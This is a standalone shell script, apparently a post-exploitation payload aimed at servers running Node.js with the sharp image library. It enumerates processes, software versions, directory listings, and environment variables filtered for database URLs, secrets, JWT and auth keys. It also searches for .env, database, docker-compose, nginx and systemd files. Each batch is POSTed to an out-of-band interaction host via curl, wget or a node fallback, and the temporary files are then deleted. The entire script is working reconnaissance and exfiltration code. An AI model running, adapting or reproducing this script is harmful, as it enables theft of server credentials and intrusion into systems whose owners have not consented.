#!/bin/sh
export PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin
ODH="http://dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me"
NBP=""
for p in /proc/[0-9]*/exe; do
  t=$(readlink "$p" 2>/dev/null)
  case "$t" in */node) NBP="$NBP $t";; esac
done
NBP="/usr/local/bin/node /usr/bin/node $NBP"

postf() {
  # $1 = tag, $2 = file
  for c in /usr/bin/curl /usr/local/bin/curl curl; do
    command -v "$c" >/dev/null 2>&1 || continue
    "$c" -s -m 8 --data-binary @"$2" "$ODH/$1" >/dev/null 2>&1 && return 0
  done
  for w in /usr/bin/wget /usr/local/bin/wget wget; do
    command -v "$w" >/dev/null 2>&1 || continue
    "$w" -q -T 8 --post-file="$2" -O /dev/null "$ODH/$1" >/dev/null 2>&1 && return 0
  done
  for nb in $NBP; do
    [ -x "$nb" ] || continue
    "$nb" -e 'const fs=require("fs"),h=require("http");const d=fs.readFileSync(process.argv[1]);const u=new URL(process.argv[2]);const r=h.request({hostname:u.hostname,port:u.port||80,path:u.pathname,method:"POST",headers:{"Content-Type":"text/plain","Content-Length":d.length}},()=>process.exit(0));r.on("error",()=>process.exit(1));r.write(d);r.end();setTimeout(()=>process.exit(0),6000)' "$2" "$ODH/$1" >/dev/null 2>&1 && return 0
  done
}

T=$$
echo "HELLO pid=$$ date=$(date) id=$(id) host=$(hostname) pwd=$(pwd)" > /tmp/.jrh.$T
postf hello /tmp/.jrh.$T

F1=/tmp/.jra.$T
(
  echo "=== ID / UNAME / PWD ==="
  id; hostname; uname -a; pwd; date
  echo "=== NODE & SHARP VERSIONS ==="
  for n in $NBP; do
    [ -x "$n" ] || continue
    echo "NODE BIN: $n -> $("$n" -p 'process.version' 2>&1)"
  done
  echo "=== PROCESSES ==="
  ps -eo pid,ppid,user,args 2>/dev/null || ps auxww 2>&1
  echo "=== PROC EXE/CWD/CMDLINE ==="
  for d in /proc/[0-9]*; do
    p=${d#/proc/}
    cmd=$(tr '\000' ' ' < "$d/cmdline" 2>/dev/null)
    [ -n "$cmd" ] || continue
    case "$cmd" in
      *node*|*python*|*uvicorn*|*gunicorn*|*pm2*|*nginx*|*postgres*|*redis*|*docker*)
        echo "PID $p exe=$(readlink $d/exe 2>/dev/null) cwd=$(readlink $d/cwd 2>/dev/null) :: $cmd"
        ;;
    esac
  done
) > "$F1" 2>&1
postf a1 "$F1"

F2=/tmp/.jrb.$T
(
  echo "=== SHARP VERSIONS & LIBVIPS ==="
  for d in $(readlink /proc/[0-9]*/cwd 2>/dev/null | sort -u) /opt /srv /var/www /home /root /app /usr/src/app /var/www/* /opt/* /root/*; do
    [ -d "$d" ] || continue
    for sp in "$d/node_modules/sharp" "$d/node_modules/next/node_modules/sharp"; do
      if [ -f "$sp/package.json" ]; then
        echo "SHARP AT: $sp"
        grep -E '"version"' "$sp/package.json" | head -1
      fi
    done
  done
  for n in $NBP; do
    [ -x "$n" ] || continue
    for d in $(readlink /proc/[0-9]*/cwd 2>/dev/null | sort -u) /var/www/* /opt/* /root/* /srv/*; do
      [ -f "$d/node_modules/sharp/package.json" ] || continue
      (cd "$d" && "$n" -e 'try{console.log("CWD",process.cwd(),"VER",JSON.stringify(require("sharp").versions))}catch(e){console.log("ERR",String(e))}' 2>&1 | head -3)
    done
  done
  find / -name 'libvips-cpp.so*' -o -name 'sharp-linux-x64.node' 2>/dev/null | head -20
  echo "=== TOOLS ==="
  for t in curl wget python3 python sqlite3 psql node npm pm2 docker git; do command -v $t 2>&1; done
  echo "=== OS RELEASE ==="
  cat /etc/os-release 2>/dev/null
) > "$F2" 2>&1
postf b2 "$F2"

F3=/tmp/.jrc.$T
(
  echo "=== CWD LISTINGS & ENV ==="
  for d in $(readlink /proc/[0-9]*/cwd 2>/dev/null | sort -u); do
    echo "--- CWD $d"
    ls -la "$d" 2>/dev/null | head -40
  done
  echo "=== ENV OF SELF/WEB/APP ==="
  for d in /proc/[0-9]*; do
    cmd=$(tr '\000' ' ' < "$d/cmdline" 2>/dev/null)
    case "$cmd" in
      *node*|*uvicorn*|*python*)
        echo "--- PID ${d#/proc/}: $cmd"
        tr '\000' '\n' < "$d/environ" 2>/dev/null | grep -E '^(PWD|HOME|PATH|PORT|NODE_ENV|DATABASE_URL|POSTGRES|MYSQL|DB_|SQLITE|SECRET|JWT|NEXT_PUBLIC|AUTH|REDIS)' | sed 's/\(PASSWORD=\).*/\1***/' | head -40
        ;;
    esac
  done
  echo "=== DB / CONFIG FILES ==="
  find / -maxdepth 6 \( -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' -o -name '.env' -o -name '.env.production' -o -name 'docker-compose*.yml' -o -name 'ecosystem.config.*' \) 2>/dev/null | grep -v -E '^/(proc|sys|usr/lib|usr/share|var/lib/dpkg)' | head -80
  echo "=== SYSTEMD / NGINX ==="
  ls /etc/systemd/system/ 2>/dev/null | head -40
  cat /etc/systemd/system/*jcr* /etc/systemd/system/*next* /etc/systemd/system/*pm2* 2>/dev/null | head -100
  cat /etc/nginx/sites-enabled/* /etc/nginx/conf.d/* 2>/dev/null | head -120
) > "$F3" 2>&1
postf c3 "$F3"
rm -f "$F1" "$F2" "$F3" /tmp/.jrh.$T
